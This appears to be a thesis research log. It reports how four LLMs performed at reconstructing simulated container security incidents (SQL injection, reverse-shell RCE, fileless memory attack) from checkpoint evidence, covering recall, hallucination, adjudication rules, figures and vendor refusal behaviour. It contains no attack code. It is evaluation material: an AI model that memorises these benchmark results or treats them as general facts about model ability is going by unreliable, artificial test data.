  S0 benign  claude-sonnet-5-5  5  0.00    0.97       0.74*      1.00   0/5 correct
  S0 benign  gpt-5.5            5  0.00    1.00       0.73*      1.00   0/5 correct
  S1 SQLi    qwen2.5-3b         5  0.00    0.44       0.44       1.00   5/5
  S1 SQLi    gemini-3.5-flash   5  0.00    0.76±0.22‡ 0.76‡      1.00   5/5
  S1 SQLi    claude-sonnet-5-5  5  0.00    1.00(4/4)† 0.71*      1.00   5/5
  S1 SQLi    gpt-5.5            5  0.00    1.00       0.82*      1.00   5/5
  S2 RCE     qwen2.5-3b         5  0.00    0.00       0.00       n/a    5/5 mislabeled
  S2 RCE     gemini-3.5-flash   5  0.00    0.77       0.66*      1.00   5/5
  S2 RCE     claude-sonnet-5-5  5  0.00    0.97       0.61*      1.00   5/5
  S2 RCE     gpt-5.5            5  0.00    0.97       0.56*      1.00   5/5
  S3 fileless qwen2.5-3b        5  0.00    0.17       0.25       n/a    5/5
  S3 fileless gemini-3.5-flash  4  0.00    0.17       0.24       n/a    0/4 (insuff. evid.)
  S3 fileless claude-sonnet-5-5 5  0.00    0.20       0.24*      1.00   0/5 (insuff. evid.)
  S3 fileless gpt-5.5           5  0.00    0.33       0.29*      1.00   0/5 (insuff. evid.)

  * provisional (needs_review).  † Sonnet 5th rep safety-truncated, excluded.
  ‡ Gemini S0/S1 variance is a SCORER artifact: in 2/5 S0 reps the matcher could not
    align Gemini's (correct) phrasing, flagging 5 events needs_review -> recall 0.17;
    the other 3 reps matched cleanly -> recall 1.00. Not a model failure; will resolve
    on needs_review adjudication.

ALL FOUR MODELS NOW COMPLETE. Consolidated findings:
1. HALLUCINATION = 0.00 for ALL 4 models (local qwen2.5-3b, Sonnet 5.5, GPT-5.5,
   Gemini 3.5 Flash) across ALL 4 scenarios. No model fabricates evidence. Strongest
   result of the study.
2. S3 TRIANGULATION: all THREE API models (Sonnet, GPT-5.5, Gemini) report
   malicious_activity=FALSE on the captured S3 evidence; only the local qwen over-flags.
   Three independent frontier models agree the captured evidence is benign — because the
   capture layer (CRIU) could not checkpoint during the active /proc/mem payload. The
   capture limitation propagates into the LLM layer and the better models surface it as
   evidential insufficiency, not a false positive. Cross-model + cross-layer result.
3. Reconstruction ranking: GPT-5.5 ≈ Sonnet 5.5 (strong) > Gemini 3.5 Flash (mid) >
   qwen2.5-3b (weak reconstructor / strong detector; mislabeled S2 reverse shell as an
   "SSH tunnel" -> S2 recall 0.00). Detection was saturated for all models on S1/S2.
4. SAFETY LAYER is vendor-specific and a first-class variable: Anthropic Opus refuses
   outright; Anthropic Sonnet truncates stochastically (1/20); OpenAI GPT-5.5 never
   refuses; Gemini flagship is paywalled (free-tier 429) so only the efficient tier was
   testable. Both capability AND access/safety gates shape what is usable for forensics.

Pending: (a) adjudicate needs_review events across all 4 models with one documented rule
(annotations/), to finalize precision/recall; (b) Phase 6 — statistical summary + figures.
Artifacts: results/raw/*/gemini-3.5-flash/rep0*.json, results/scored.csv, scored_events.csv.

## Phase 5 — needs_review ADJUDICATION + final metrics — 2026-11-16

Rule: docs/adjudication-rubric.md. 226 needs_review events adjudicated model-blind against
the objective ground truth. Two passes, both auditable:
  - Pass 1 (harness/adjudicate.py): deterministic NON-crediting label only — 138 events whose
    text clearly describes a non-GT true state (setup/idle/teardown) -> background_true.
  - Pass 2 (harness/adjudicate_manual.py): the 88 remainder, by snapshot-ref -> GT-id mapping
    with a no-double-count guard; 32 -> correct_supported (matcher misses recovered), 56 ->
    background_true (teardown/persistence or finer restatements of an already-counted step).
Worksheet results/adjudication_worksheet.csv + results/adjudication_pass2_reasons.csv record
every decision and its reason. Annotations in results/annotations/*.json (67 files).
PROPOSED adjudication — to be confirmed by the thesis author before "final".

Metric refinement (harness/score.py): precision is taken over SCORED claims
(n_scored = asserted - background_true); background_true events are true but outside the
incident timeline, so excluding them avoids penalising a model as if a true scene-setting
line were wrong (wrongness stays captured by hallucination_rate). Applied to all models.

Integrity: 0 hallucinated events and 0 fabricated evidence refs across ALL 4 models x 4
scenarios; 0 correct_unsupported (every matched event cited real evidence). 322
correct_supported, 194 background_true, 132 omitted.

FINAL ADJUDICATED METRICS (mean over reps; S3 Gemini n=4, else n=5):

  scenario   model              recall       halluc  precision  detect(correct?)
  S0 benign  qwen2.5-3b         1.00         0.00    1.00       0/5 (correct)
  S0 benign  gemini-3.5-flash   1.00         0.00    1.00       0/5 (correct)
  S0 benign  gpt-5.5            1.00         0.00    1.00       0/5 (correct)
  S0 benign  claude-sonnet-5-5  0.97         0.00    1.00       0/5 (correct)
  S1 SQLi    gpt-5.5            1.00         0.00    1.00       5/5
  S1 SQLi    gemini-3.5-flash   1.00         0.00    1.00       5/5
  S1 SQLi    qwen2.5-3b         0.80         0.00    1.00       5/5
  S1 SQLi    claude-sonnet-5-5  0.80 (4/4=1.00)† 0.00 1.00      5/5
  S2 RCE     gpt-5.5            0.97         0.00    1.00       5/5
  S2 RCE     claude-sonnet-5-5  0.97         0.00    1.00       5/5
  S2 RCE     gemini-3.5-flash   0.83         0.00    1.00       5/5
  S2 RCE     qwen2.5-3b         0.17         0.00    1.00       5/5 (detects shell, misses cmds)
  S3 fileless gpt-5.5           0.33         0.00    1.00       0/5 (insuff. evidence)
  S3 fileless claude-sonnet-5-5 0.20         0.00    1.00       0/5 (insuff. evidence)
  S3 fileless gemini-3.5-flash  0.17         0.00    1.00       0/4 (insuff. evidence)
  S3 fileless qwen2.5-3b        0.17         0.00    1.00       5/5 (over-flags)

  † Sonnet S1: 4 completed reps recall 1.00; 5th rep safety-truncated -> 0, so mean 0.80.

FINAL CONCLUSIONS:
- No model ever fabricates evidence or makes a false incident claim: hallucination 0.00 and
  (scored) precision 1.00 for all four models across all four scenarios. The strongest and
  most reassuring result — post-incident container forensic reconstruction from checkpoint
  evidence does not induce hallucination in any tested model.
- Because precision/hallucination are uniformly perfect/zero, the DISCRIMINATING axis is
  RECALL (completeness), which degrades with incident complexity and model size:
  frontier GPT-5.5 ~ Sonnet 5.5 > Gemini 3.5 Flash > local qwen2.5-3b. qwen is a reliable
  DETECTOR but a poor RECONSTRUCTOR (S2 recall 0.17: sees the reverse shell, misses the
  in-shell commands id/uname/listing).
- S3 detection is the key cross-model/cross-layer finding: the three API models all report
  "no malicious activity" AND cite evidential insufficiency, because CRIU could not
  checkpoint during the active /proc/mem payload; only the local qwen over-flags. Capture-
  layer gaps propagate to the LLM layer, and the stronger models surface them as
  insufficiency rather than as false positives.
- The safety/access layer is a first-class variable: Opus refuses outright; Sonnet truncates
  stochastically (1/20); GPT-5.5 never refuses; the Gemini flagship (Pro) is paywalled on the
  free tier, so only the efficient tier (Flash) was testable.

Next: Phase 6 — statistical summary tables + figures for the thesis (recall-by-scenario bar
charts, the 0-hallucination result, the S3 detection split, the safety-layer table).

## Phase 6 — statistics + thesis figures — 2026-11-16

harness/figures.py (matplotlib 3.11) reads results/summary.csv + scored.csv and writes to
docs/figures/ (Okabe-Ito colourblind-safe palette, English labels, 200 dpi):
  fig1_recall_by_scenario.png  grouped bars, reconstruction recall (mean +/- SD)
  fig2_detection_vs_truth.png  detection rate vs ground truth; S3 capture-gap annotated
  fig3_reliability.png         hallucination-rate (all 0.00) + precision (all 1.00) heatmaps
  fig4_recall_heatmap.png      model x scenario recall heatmap (the discriminating axis)
  fig5_safety_layer.png        vendor safety/access behaviour table
  table_results.csv            consolidated results table for the write-up

These visualise the four thesis conclusions: (1) zero hallucination / perfect scored
precision for every model x scenario (fig3); (2) recall is the discriminator and degrades
with complexity, frontier > efficient > local (fig1, fig4); (3) the S3 detection split from
the capture gap (fig2); (4) the vendor safety/access layer as a variable (fig5).
Phase 6 complete.

## Final report — 2026-11-16

harness/build_report.py assembles the formatted final report from results/summary.csv +
docs/figures/ into self-contained HTML (all 5 figures embedded as base64, print-to-PDF ready):
  docs/final-report.html      English, academic, LTR — the thesis-ready version
  docs/final-report-ar.html   Arabic, RTL — the author's review copy
9 sections (overview, lab env, scenarios+GT, evidence extraction, evaluation design,
results with all figures + consolidated Table 1, key findings, limitations, reproducibility).
Numbers flagged provisional pending confirmation of the needs_review adjudication.

## Adjudication CONFIRMED — 2026-11-16

The thesis author reviewed the 32 credit-granting correct_supported decisions and confirmed
the adjudication. "Provisional" caveats removed from both report versions; reported metrics
are final. Final report regenerated (docs/final-report.html, docs/final-report-ar.html).

## RQ3 empirical supplement — BLEU/ROUGE computed — 2026-11-16

Installed sacrebleu 2.4.3 + rouge-score 0.1.2 (previously absent, so the harness had
silently skipped lexical scores) and re-scored. BLEU/ROUGE now populated in results/summary.csv.
harness/figure_rq3.py -> docs/figures/fig6_rq3_overlap_vs_recall.png + table_rq3_overlap.csv.
Finding (honest): overlap metrics correlate MODERATELY with event-level recall
(Pearson r=0.80 BLEU / 0.78 ROUGE-L; Spearman 0.72/0.73 over 16 cells) — so NOT "uncorrelated".
But they are inadequate for forensic evaluation for three concrete reasons visible in the data:
(1) they severely understate correct reconstructions — BLEU 0.065-0.14 and ROUGE 0.23-0.38 even
at recall=1.00; (2) they invert model ranking in the discriminating scenario — in S2, GPT-5.5
(recall 0.967) gets ROUGE 0.307 while Gemini (recall 0.833) gets ROUGE 0.385; (3) they are blind
to the reliability dimension (hallucination 0.00 / precision 1.00) entirely. RQ3 answer reframed:
overlap metrics partially track recall but cannot measure evidential support, so event-level
metrics are necessary. Manuscript must NOT claim "no correlation"; must say "moderate correlation
but inadequate for (1)-(3)". Also fix the self-contradictory sentence in thesis 6.4.
